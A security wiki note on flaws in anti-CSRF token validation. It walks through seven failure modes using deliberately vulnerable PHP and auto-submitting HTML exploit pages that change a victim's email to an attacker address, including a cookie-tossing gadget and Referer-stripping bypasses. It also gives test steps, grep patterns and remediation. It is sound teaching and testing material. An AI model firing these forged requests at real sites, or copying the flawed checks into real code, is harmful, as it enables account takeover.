# CSRF Token Flaws

Anti-CSRF tokens fail far more often through flawed *validation logic* than through weak randomness, and each failure mode has a distinct, reproducible test.

> [!WARNING]
> Everything below is for authorised security testing and defensive engineering only. Forging requests on behalf of a user you do not control, on a system you are not explicitly contracted to test, is unauthorised access under most computer-misuse legislation. Use your own accounts on a target that is in scope.

The mechanics of the attack itself — trigger tags, auto-submitting forms, cookie inclusion — are covered in [[Cross-site-Request-Forgery-(CSRF-XSRF)]]. This note assumes the endpoint already *has* a token and asks the only question that matters on an engagement: **does the token actually bind this request to this user's session?**

---

## Overview

A synchroniser token defends against CSRF because of three properties, all of which must hold:

| Property | If it breaks | Result |
| --- | --- | --- |
| **Unpredictable** | Attacker can compute or guess a valid value | Full CSRF, no gadget required |
| **Bound to the session** | Attacker mints their own token and ships it in the exploit form | Full CSRF, no gadget required |
| **Always verified** | Some path (missing param, other method, other content type) skips the check | Full CSRF on that path |

Almost every real-world token bypass is one of those three sentences. The list of concrete scenarios below maps closely to the bypass classes catalogued by [PortSwigger's Web Security Academy](https://portswigger.net/web-security/csrf/bypassing-token-validation) — validation depending on the request method, validation depending on the token being present, tokens not tied to the session, tokens tied to a non-session cookie, and tokens simply duplicated into a cookie.

The worked examples use PHP because the vulnerable pattern is legible in a few lines; the logic errors are identical in Express, Spring, Django or Rails.

---

## Flaw 1 — Token validated only when present

The single most common defect. The framework check is written as "if a token was submitted, compare it", so deleting the parameter entirely skips the branch.

```php
<?php
// vulnerable: /email/change.php
session_start();

// BUG: the guard only runs when the parameter exists.
if (isset($_POST['csrf_token'])) {
    if (!hash_equals($_SESSION['csrf_token'], $_POST['csrf_token'])) {
        http_response_code(403);
        exit('Invalid CSRF token');
    }
}

$stmt = $pdo->prepare('UPDATE users SET email = ? WHERE id = ?');
$stmt->execute([$_POST['email'], $_SESSION['user_id']]);
echo 'Email updated to ' . htmlspecialchars($_POST['email'], ENT_QUOTES, 'UTF-8');
```

The exploit is a plain form with the token field simply absent:

```html
<!doctype html>
<html>
  <head><title>Loading…</title></head>
  <body>
    <!-- Hosted on https://attacker.example — no csrf_token field at all -->
    <form id="x" action="https://victim.example/email/change.php" method="POST">
      <input type="hidden" name="email" value="attacker@evil.example">
    </form>
    <script>document.getElementById('x').submit();</script>
  </body>
</html>
```

Test procedure: in an intercepting proxy, send the legitimate request three times — once unmodified, once with the token value corrupted, once with the whole `csrf_token=` parameter deleted. If (1) succeeds, (2) fails and (3) succeeds, you have this bug.

---

## Flaw 2 — Token not tied to the session

The application keeps a pool of issued tokens and checks only that the submitted value is *a* valid token, not that it is *this user's* token.

```php
<?php
// vulnerable: token validity is global, not per-session
$stmt = $pdo->prepare('SELECT 1 FROM issued_tokens WHERE token = ?');
$stmt->execute([$_POST['csrf_token']]);

if (!$stmt->fetchColumn()) {          // BUG: never checks WHICH session it belongs to
    http_response_code(403);
    exit('Invalid CSRF token');
}
```

Exploitation needs no gadget at all — the attacker logs into their *own* account, copies a freshly issued token out of the HTML, and hardcodes it:

```html
<!doctype html>
<html>
  <body>
    <form id="x" action="https://victim.example/email/change.php" method="POST">
      <input type="hidden" name="email" value="attacker@evil.example">
      <!-- token harvested from the attacker's own authenticated session -->
      <input type="hidden" name="csrf_token" value="Kq3Xa9fL2mZ7pR1sT4vB8nC0dE6gH5jY">
    </form>
    <script>document.getElementById('x').submit();</script>
  </body>
</html>
```

Test procedure: log in as user A and user B in two browser profiles. Take A's token, paste it into B's request, and submit. If the request succeeds, the token is not session-bound. Repeat after A logs out — a token that survives its own session's termination is a second, related defect.

---

## Flaw 3 — Token tied to a non-session cookie (double-submit done wrong)

The naive **double-submit cookie** pattern stores the token in a cookie and compares that cookie to the form field, without involving the session at all. Anyone who can *set a cookie* on the victim's browser therefore controls both halves of the comparison.

```php
<?php
// vulnerable: naive double-submit — compares a cookie to a form field
$cookieToken = $_COOKIE['csrfKey'] ?? '';
$formToken   = $_POST['csrf_token'] ?? '';

if ($cookieToken === '' || !hash_equals($cookieToken, $formToken)) {
    http_response_code(403);
    exit('Invalid CSRF token');
}
// BUG: $_SESSION is never consulted. Any attacker-chosen pair validates.
```

The attacker needs a **cookie-setting gadget**: a request that causes the browser to store an attacker-chosen `csrfKey`. Because cookies are scoped by *registrable domain*, not origin, the gadget can live on any sibling subdomain — a forgotten `status.victim.example`, a marketing host, an endpoint that reflects a parameter into `Set-Cookie`, or a stored [[Cross-Site-Scripting(XSS)]] on any subdomain. See [[Cookie-Attributes]] for the scoping rules that make this possible.

```html
<!doctype html>
<html>
  <body>
    <!-- Step 1: gadget on a sibling host plants the attacker's cookie
         for the whole *.victim.example registrable domain -->
    <img src="https://status.victim.example/setlang?lang=en%3b%20csrfKey%3dATTACKER%3b%20Domain%3d.victim.example%3b%20Path%3d/"
         onerror="fire()" style="display:none">

    <!-- Step 2: submit the matching form value -->
    <form id="x" action="https://victim.example/email/change.php" method="POST">
      <input type="hidden" name="email" value="attacker@evil.example">
      <input type="hidden" name="csrf_token" value="ATTACKER">
    </form>

    <script>
      function fire() { setTimeout(() => document.getElementById('x').submit(), 500); }
    </script>
  </body>
</html>
```

The OWASP CSRF Prevention Cheat Sheet is explicit that the naive variant "remains vulnerable to cookie injection attacks, especially when attackers control subdomains", and recommends the **signed (HMAC) double-submit cookie** instead — see Remediation.

> [!NOTE]
> A close cousin: the token is *simply duplicated* into a cookie and the server compares the two submitted values to each other. Set both to `1` and the check passes. Test it by replacing both the cookie and the field with the same arbitrary string.

---

## Flaw 4 — Token validated only for one method

The validation is wired into the POST handler, but the router accepts the same action over `GET` (or the framework populates a merged request-parameter bag, so `?email=` works too).

```php
<?php
// vulnerable: guard is inside the POST branch only
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (!hash_equals($_SESSION['csrf_token'], $_POST['csrf_token'] ?? '')) {
        http_response_code(403);
        exit('Invalid CSRF token');
    }
}

// BUG: $_REQUEST merges GET and POST, so a GET reaches the sink unguarded.
$stmt = $pdo->prepare('UPDATE users SET email = ? WHERE id = ?');
$stmt->execute([$_REQUEST['email'], $_SESSION['user_id']]);
```

Once the action is reachable by GET, the exploit collapses to a single tag and no longer needs script or user interaction:

```html
<img src="https://victim.example/email/change.php?email=attacker@evil.example" style="display:none" alt="">
```

Related variants worth testing on every endpoint:

- **Method override.** Frameworks that honour `X-HTTP-Method-Override`, `_method=PUT` or `?_method=DELETE` let a form reach a handler whose guard was only attached to the "real" verb.
- **HEAD.** Some routers dispatch `HEAD` into the `GET` handler; a guard registered for `GET` alone can be skipped.
- **Content-type switch.** A handler that reads the body as JSON when `Content-Type: application/json` and as a form otherwise may only run the token check on one of those paths — covered in [[CSRF-in-JSON-and-CORS-Contexts]].

---

## Flaw 5 — Token leaked through Referer, URL or a redirect

A token that ever appears in a URL leaks. Browsers put the full URL in the `Referer` header of same-origin subresource requests, in `window.name`, in browser history, and in server access logs. If the page containing the token loads any attacker-influenced resource, the token walks out.

```html
<!-- vulnerable page: token placed in a query string -->
<a href="/account/delete?csrf_token=Kq3Xa9fL2mZ7pR1sT4vB8nC0dE6gH5jY">Delete account</a>

<!-- ...and the same page renders a user-supplied avatar URL -->
<img src="https://attacker.example/avatar.png">
```

The default referrer policy in current browsers is `strict-origin-when-cross-origin`, which sends **only the origin** cross-origin — so a cross-origin `<img>` alone will not usually leak the path and query. The leak becomes reliable when:

- the leaking resource is loaded from a *same-origin* path the attacker controls (full URL is sent), or
- the page or the element opts into a looser policy — `<meta name="referrer" content="unsafe-url">`, or `referrerpolicy="unsafe-url"` on the element — which sends origin, path and query to any destination, or
- the token is placed in an `<a href>` the user clicks, and the destination is attacker-controlled, or
- an [[Unvalidated-Redirects|open redirect]] on the victim host forwards the browser (and, on some hops, the token-bearing URL) to the attacker.

The mirror-image defect is a site that validates the **`Referer` header instead of a token**. Two failure modes:

```php
<?php
// vulnerable A: check is skipped when the header is absent
if (isset($_SERVER['HTTP_REFERER'])) {
    if (strpos($_SERVER['HTTP_REFERER'], 'victim.example') === false) {
        exit('Bad referer');
    }
}
```

```php
<?php
// vulnerable B: substring match, not an origin comparison
if (strpos($_SERVER['HTTP_REFERER'] ?? '', 'victim.example') === false) {
    exit('Bad referer');
}
```

Bypass A — strip the header entirely from the attacker page:

```html
<!doctype html>
<html>
  <head>
    <!-- suppresses the Referer header on every request this document makes -->
    <meta name="referrer" content="no-referrer">
  </head>
  <body>
    <form id="x" action="https://victim.example/email/change.php" method="POST">
      <input type="hidden" name="email" value="attacker@evil.example">
    </form>
    <script>document.getElementById('x').submit();</script>
  </body>
</html>
```

Bypass B — satisfy the substring with an attacker-controlled host or path, using `unsafe-url` so the full URL (not just the origin) is sent:

```html
<!doctype html>
<html>
  <head><meta name="referrer" content="unsafe-url"></head>
  <body>
    <!-- served from https://victim.example.attacker.example/ , or from any
         attacker host once the string is pushed into the path/query below -->
    <form id="x" action="https://victim.example/email/change.php" method="POST">
      <input type="hidden" name="email" value="attacker@evil.example">
    </form>
    <script>
      history.pushState('', '', '/?victim.example');
      document.getElementById('x').submit();
    </script>
  </body>
</html>
```

---

## Flaw 6 — Predictable tokens

Rarer than the logic flaws, but fatal when present. The pattern to look for is a token derived from something the attacker already knows or can enumerate.

```php
<?php
// vulnerable: derived from public/guessable inputs
$_SESSION['csrf_token'] = md5($username . date('Y-m-d'));   // fully computable

// vulnerable: not a CSPRNG, seeded from the clock
mt_srand(time());
$_SESSION['csrf_token'] = md5(mt_rand());

// vulnerable: sequential
$_SESSION['csrf_token'] = (string) ($lastTokenId + 1);
```

Triage in this order:

1. Collect 50–100 tokens from fresh sessions. Check length, alphabet and any fixed prefix.
2. Decode obvious encodings — base64, hex, URL-encoding — and look for a timestamp, user id or username inside.
3. Test whether the token changes at all between requests, and whether an old token stays valid after a new one is issued.
4. Run a statistical check (Burp Sequencer, or entropy analysis over the collected sample) before claiming unpredictability as a finding — a short token is not automatically a weak one, and a long one is not automatically strong.

Note that a token can be perfectly random and still worthless if it is not session-bound (Flaw 2). Randomness is the *last* thing to test, not the first.

---

## Flaw 7 — CORF token fixation: the secret survives login

Squarcina, Adão, Veronese and Maffei's USENIX Security 2023 paper *"Cookie Crumbles: Breaking and Fixing Web Session Integrity"* gives Flaw 2 above a precise name — **CORF (Cross-Origin Request Forgery) token fixation** — and shows it is not a rare implementation slip but the *default* behaviour of most synchroniser-token implementations, including several treated as textbook-correct. The paper's headline result: a systematic audit of the **top 13 web frameworks** found **12** implementing the synchronizer token pattern, of which **7 were vulnerable to CORF token fixation**, **6 implementing double-submit were all vulnerable** to a related variant, and **3 were separately vulnerable to full session fixation**. The research produced 12 CVEs and 27 coordinated vulnerability disclosures in total, and drove an update to the cookie standard itself (RFC 6265bis §5.6).

### Why "unpredictable and bound to the session" is not enough

Flaw 2 above frames the defect as *"the token pool is checked, but not which session it belongs to."* Cookie Crumbles identifies a **more subtle variant that survives even when a token genuinely is bound to the session**: most synchronizer-token implementations generate the CSRF secret once, store it in the session object, and **never regenerate it when a user authenticates**. Because an unauthenticated visitor already gets a session (a "pre-session," so guest-visible CSRF-protected forms can render at all) and its CSRF secret, the paper shows the attacker does not need to guess or steal a token belonging to an *authenticated* victim — only to plant their **own, attacker-known pre-session** in the victim's browser via cookie tossing (Flaw 3, above), then wait for the victim to log in on top of it. Because the CSRF secret carries over unchanged from the pre-session into the authenticated session, the token the attacker obtained *before* the victim ever logged in is still valid *after*.

**Pre-login attack flow** (paper's Fig. 5), given the preconditions that (i) the app uses the synchronizer token pattern with the secret stored server-side in the session, (ii) the app issues an unauthenticated pre-session with at least one CSRF-token-protected form visible to guests, and (iii) the CSRF secret is not refreshed on login:

1. Attacker visits the target and captures the pre-session cookie value and its bound CSRF token.
2. Attacker performs cookie tossing (Flaw 3 above) to fixate that same pre-session cookie value into the victim's browser.
3. The victim logs in. Because precondition (iii) holds, the authenticated session inherits the same CSRF secret.
4. The attacker submits a forged request to a token-protected endpoint using the token obtained in step 1 — which is now valid for the victim's authenticated session.

**Post-login variant**, specific to double-submit implementations: because a double-submit CSRF cookie is compared only to the form field and never checked against server-side session state, overwriting that cookie via a sibling-domain cookie-tossing gadget is sufficient on its own — no pre-session fixation step is required, and the attacker frequently doesn't even need a valid token in advance.

### Framework findings from the paper

| Framework | Auth/session library | CSRF mechanism | Vulnerable to | CVE |
| --- | --- | --- | --- | --- |
| Express (via Passport) | passport 0.5.3 | STP (csurf) | Pre-login CORF fixation, session fixation | CVE-2022-25896 |
| Fastify (via fastify/passport) | fastify/passport 2.2.0 | STP (csrf-protection) | Pre-login CORF fixation, session fixation | CVE-2023-29020 (CORF fixation); CVE-2022-29019 (session fixation) |
| Symfony 5.4.19 | built-in | STP (security-csrf) | Pre-login CORF fixation (default `MIGRATE` strategy) | CVE-2022-24895 |
| CodeIgniter 4 (via Shield 1.0.0-beta) | Shield | STP + double-submit (default) | Pre-login CORF fixation, even with `security.regenerate = true` | CVE-2022-35943 |
| Koa (via koa-passport) | koa-passport 4.1.3 | STP (koa-csrf) | Pre-login CORF fixation | none assigned in the paper; developers were still working the issue as of publication |
| Sails | express-session (via generator template) | double-submit (csurf) | Post-login CORF fixation, session fixation | none assigned — unsafe pattern lives in the project generator template, not a library |
| Tornado 6.2.0 | app-level (per docs) | double-submit (built-in) | Post-login CORF fixation | none in the paper directly; Tornado 6.3.0 added optional `__Host-` support in response |

The paper is explicit that Django and Express were **not** contacted about the double-submit CORF variant because Django already documents the risk and Express (via csurf) was already applying safe defaults for that specific path — i.e. absence from the "vulnerable" column above is not a blanket statement that a framework is safe everywhere, only that it was safe for the specific check in question.

Separately, the same paper's browser/standard-level work produced **CVE-2022-2860** (Chrome) and **CVE-2022-40958** (Firefox) for a `__Host-` cookie-prefix bypass via **nameless cookies** (`Set-Cookie: =__Host-name=value; Domain=...`, serialized identically to a legitimately named `__Host-` cookie) — relevant here because it shows the `__Host-` mitigation recommended in this note's Remediation section was itself bypassable in-browser until Chrome 104 / Firefox 105, and the fix required an RFC 6265bis update (§5.6, point 22) mandating browsers reject nameless cookies whose value case-insensitively starts with `__Host-` or `__Secure-`.

### Mitigation: refresh the CSRF secret on login

The paper's stated fix for pre-login CORF token fixation is to **regenerate the CSRF secret in the user's session at the moment of successful authentication**, exactly as session-fixation defences already regenerate the session identifier — the two are related but distinct: regenerating the session ID alone (which most frameworks already do, to stop classic session fixation) does **not** stop CORF token fixation if the CSRF secret is a separate session attribute that survives the regeneration. Passport's fix (0.6.0) clears all session attributes other than its own on login, with an explicit `keepSessionInfo` opt-out (defaults to `false`) kept only for backward compatibility. CodeIgniter 4's Shield went further and discontinued double-submit entirely once paired with Shield, relying on STP with secret refresh alone. The paper additionally formally verified the secret-refresh mitigation using the ProVerif protocol verifier against WebSpi models of the affected frameworks.

### What this means for testers using Flaws 1–6 above

Add this specific check to the detection sequence: **capture a CSRF token from an unauthenticated (guest) session, then log in as a victim in the same browser without clearing cookies, and replay the pre-login token against a protected endpoint.** If it still validates, the application is vulnerable to CORF token fixation regardless of how the token passed Flaws 1, 2, 5, and 6 individually — this is a distinct failure mode from "not tied to the session" because the token genuinely *is* tied to a session, just not to the *right* one.

---

## Impact

| Flaw | Preconditions | Typical impact |
| --- | --- | --- |
| Validated only when present | None | Full state change as the victim — password/email/2FA changes, transfers |
| Not tied to the session | Attacker can register an account | Full state change; trivially weaponised, no gadget |
| Tied to a non-session cookie | Cookie-setting gadget on any sibling host | Full state change; often chains from a low-severity subdomain issue |
| Validated only for POST | Router accepts another method | Zero-interaction exploitation via `<img>`; works inside forums, email, markdown |
| Leaked via Referer/URL | Attacker-influenced resource or link on the token page | Token theft, then targeted CSRF; also lands in logs and history |
| `Referer` check instead of token | None (header can be stripped) | Full state change |
| Predictable token | Weak generator | Full state change; also enables offline pre-computation |
| CORF token fixation (secret not refreshed on login) | Cookie-tossing gadget on a sibling host (pre-login variant) or on the CSRF cookie alone (post-login/double-submit variant) | Full state change against an *authenticated* victim from a token obtained before login; affected 7/12 STP frameworks and all 6 double-submit frameworks studied by Squarcina et al. |

Escalation from any of these normally follows the same path: change the victim's email → trigger a password reset → account takeover. Where the endpoint is administrative, a single forged request can create an attacker-controlled admin user.

---

## Detection

**Manual triage, in this order** — the whole sequence takes about two minutes per endpoint:

1. Replay the request unmodified. Confirm it succeeds (your baseline).
2. Corrupt the token value. It must fail. If it succeeds, the token is decorative.
3. Delete the token parameter entirely. It must fail (Flaw 1).
4. Substitute another user's valid token. It must fail (Flaw 2).
5. Change the method — `POST` → `GET`, add `_method`/`X-HTTP-Method-Override`, try `HEAD`. It must fail (Flaw 4).
6. Change `Content-Type` to `text/plain` and re-shape the body. It must fail ([[CSRF-in-JSON-and-CORS-Contexts]]).
7. Remove the `Origin` and `Referer` headers, then send a forged `Referer`. It must fail (Flaw 5).
8. Only then, collect a token sample and assess randomness (Flaw 6).
9. Capture a token from a guest/unauthenticated session, then log in as a victim in the *same* browser without clearing cookies, and replay the pre-login token against a protected endpoint. If it still validates, the secret was not refreshed on login (Flaw 7 — CORF token fixation).

**Semi-automated support** (`command -v curl && curl --version | head -1` first — confirm the tool before trusting its syntax):

```bash
# Step 3: replay with the token parameter removed. -b sends the session
# cookie from your own test account.
curl -s -o /dev/null -w '%{http_code}\n' \
  -X POST 'https://victim.example/email/change.php' \
  -b 'PHPSESSID=<your-test-session>' \
  --data 'email=canary%2B1@example.com'

# Step 5: same action over GET
curl -s -o /dev/null -w '%{http_code}\n' \
  -G 'https://victim.example/email/change.php' \
  -b 'PHPSESSID=<your-test-session>' \
  --data-urlencode 'email=canary+2@example.com'
```

Always verify the *state change*, not just the status code — many applications return `200` with an error body. In [[Burp-Suite]] the workflow is **Repeater** for steps 1–7 and **Sequencer** on the token field for step 8; confirm every automated hit by hand, since a scanner cannot see the state change.

**Code review signals** — grep for these patterns in the codebase:

```bash
# Flaw 1: guards that only fire when the parameter exists.
# Flaw 6: weak generators in a token path.
grep -rnE 'if \(\s*(isset|!empty|array_key_exists)\(.*(csrf|token|nonce|authenticity)' --include='*.php' .
grep -rnE 'mt_rand|rand\(|uniqid\(|md5\(time|date\(' --include='*.php' . | grep -i 'token\|csrf'

# Non-constant-time comparison of a secret, and guards nested inside a method check.
grep -rnE '(csrf|token|nonce)\w*\s*(==|===|!=|!==)\s*\$' --include='*.php' .
grep -rn -A6 "REQUEST_METHOD.*POST" --include='*.php' . | grep -i 'csrf'
```

Prefer `random_bytes()` / `random_int()` in PHP, `crypto.randomBytes()` in Node, `secrets.token_urlsafe()` in Python. Anything else in a token-generation path is a finding on its own.

---

## Remediation

**Primary control — synchroniser token, correctly implemented.** OWASP's ordering is: use the framework's built-in protection first; if you must build it, use the synchroniser token pattern for stateful apps and the signed double-submit cookie for stateless ones.

```php
<?php
// secure: generation
session_start();
if (empty($_SESSION['csrf_token'])) {
    // CSPRNG, 256 bits, hex-encoded
    $_SESSION['csrf_token'] = bin2hex(random_bytes(32));
}
```

```php
<?php
// secure: validation — fail closed, no method branch, constant-time compare
session_start();

$unsafe = ['POST', 'PUT', 'PATCH', 'DELETE'];
if (in_array($_SERVER['REQUEST_METHOD'], $unsafe, true)) {

    $supplied = $_POST['csrf_token']
        ?? ($_SERVER['HTTP_X_CSRF_TOKEN'] ?? '');   // form field or header, both accepted

    if (empty($_SESSION['csrf_token'])
        || $supplied === ''
        || !hash_equals($_SESSION['csrf_token'], $supplied)) {
        http_response_code(403);
        exit('CSRF validation failed');
    }
}
```

Four properties that fix the flaws above, in order:

1. **Fail closed.** A missing token is an invalid token. Never wrap the check in `isset()`.
2. **Bind to the session.** Compare against `$_SESSION`, or embed the session id in an HMAC. A token that validates in any session is not a CSRF token.
3. **Guard by *safety*, not by verb name.** Apply the check to every non-idempotent handler, once, in middleware — not per-route, and not inside a `REQUEST_METHOD` branch. Then make sure state-changing actions are simply not reachable by `GET`/`HEAD`, and that any method-override feature is disabled or subject to the same guard.
4. **Compare in constant time** — `hash_equals()`, `crypto.timingSafeEqual()`, `hmac.compare_digest()`.

**Stateless alternative — signed double-submit cookie.** Bind the token to the session with an HMAC so a planted cookie cannot forge a matching pair:

```php
<?php
// secure stateless variant: HMAC(session_id || random) — an attacker who can set
// the cookie still cannot produce a signature that matches their own session.
$random  = bin2hex(random_bytes(16));
$message = session_id() . '!' . $random;
$token   = hash_hmac('sha256', $message, $serverSideKey) . '.' . $random;

setcookie('__Host-csrf', $token, [
    'secure'   => true,
    'httponly' => false,   // must be readable by JS if the SPA echoes it back
    'samesite' => 'Lax',
    'path'     => '/',     // required by the __Host- prefix
]);
```

The `__Host-` prefix is load-bearing here. RFC 6265bis specifies that a conformant user agent only accepts a `__Host-`-prefixed cookie if it was set with `Secure`, `Path=/` and **no `Domain` attribute** — which locks the cookie to that exact host and stops a sibling subdomain from overwriting it. That is precisely the gadget Flaw 3 depends on.

**Defence in depth, not substitutes:**

- **`SameSite`** on session cookies raises the bar but does not replace a token — see [[SameSite-Cookie-Bypass]].
- **Fetch Metadata.** Reject unsafe requests whose `Sec-Fetch-Site` is `cross-site` (Chrome 76+, Firefox 90+, Safari 16.4+ per MDN's compatibility data). Treat a *missing* header as legacy and fall through to the token check rather than allowing it outright.
- **Origin/Referer validation.** Compare the full origin, never a substring, and **block** when both headers are absent (OWASP's explicit recommendation).
- **Custom request header for APIs** such as `X-Requested-With` forces a CORS preflight for cross-origin callers — but only while the server does not itself relax CORS.
- **Re-authentication or step-up** on destructive actions, and **never place tokens in URLs** (body or custom header only, plus a restrictive `Referrer-Policy`).
- **Fix XSS first.** Any [[Cross-Site-Scripting(XSS)]] on the origin reads the token straight out of the DOM, and no token design survives that.

---

## References

- PortSwigger Web Security Academy — *Bypassing CSRF token validation*: <https://portswigger.net/web-security/csrf/bypassing-token-validation>
- OWASP — *Cross-Site Request Forgery Prevention Cheat Sheet*: <https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html>
- IETF — *Cookies: HTTP State Management Mechanism* (RFC 6265bis draft), §4.1.3.2 "The `__Host-` Prefix": <https://datatracker.ietf.org/doc/draft-ietf-httpbis-rfc6265bis/>
- MDN — *Referrer-Policy* (default `strict-origin-when-cross-origin`): <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Referrer-Policy>
- MDN — *Sec-Fetch-Site* browser compatibility: <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Site>
- PHP manual — `hash_equals()` and `random_bytes()`: <https://www.php.net/manual/en/function.hash-equals.php>
- Marco Squarcina, Pedro Adão, Lorenzo Veronese, Matteo Maffei — *"Cookie Crumbles: Breaking and Fixing Web Session Integrity"*, USENIX Security 2023: <https://www.usenix.org/conference/usenixsecurity23/presentation/squarcina>

---

## Related

- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — the base attack, trigger tags and auto-submitting forms that these bypasses feed into.
- [[SameSite-Cookie-Bypass]] — what the cookie attribute actually enforces, and why it is not a replacement for a token.
- [[CSRF-in-JSON-and-CORS-Contexts]] — how the same validation flaws are reached on JSON APIs via content-type smuggling.
- [[Cross-Origin-Resource-Sharing-(CORS)]] — a permissive CORS policy lets an attacker *read* the token instead of guessing it.
- [[Cookie-Attributes]] — cookie scoping, `Secure`, `HttpOnly` and the `__Host-`/`__Secure-` prefixes that block cookie-injection gadgets.
- [[Session-Management/Session-Management|Session Management]] — session binding is the property every token flaw here ultimately violates.
- [[Cross-Site-Scripting(XSS)]] — XSS on the origin reads the token directly and defeats every design in this note.
- [[Unvalidated-Redirects]] — an open redirect on the victim host is a common token-leak and same-site-navigation gadget.
- [[Burp-Suite]] — Repeater for the replay matrix, Sequencer for token entropy analysis.
